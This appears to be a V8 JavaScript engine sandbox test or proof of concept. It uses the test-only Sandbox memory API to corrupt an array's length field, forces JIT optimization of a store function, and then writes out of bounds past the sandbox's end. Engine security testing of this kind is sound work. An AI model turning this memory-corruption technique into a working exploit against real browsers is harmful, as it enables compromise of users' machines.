const kJSArrayType = Sandbox.getInstanceTypeIdFor("JS_ARRAY_TYPE");
const kJSArrayLengthOffset = Sandbox.getFieldOffset(kJSArrayType, "length");
const GB = 1024 * 1024 * 1024;
const TB = 1024 * GB;
const kSandboxSize = 1 * TB;

let memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));

let arr = [0.0, 1.1, 2.2, 3.3];

// Move array to a stable position in memory.
gc();
gc();

function put(i, v) {
  arr[i] = v;
}

put(0, 1.1);
__native_PrepareFunctionForOptimization(put);
put(1, 2.2);
__native_OptimizeFunctionOnNextCall(put);
put(2, 3.3);

let s = Sandbox.getAddressOf(arr);
memory.setUint32(s + kJSArrayLengthOffset, -1, true);

// Access somewhere past the end of the sandbox.
let offset = kSandboxSize + Math.random() * TB
let index = Math.floor(offset / 8);
put(index, 1.1);
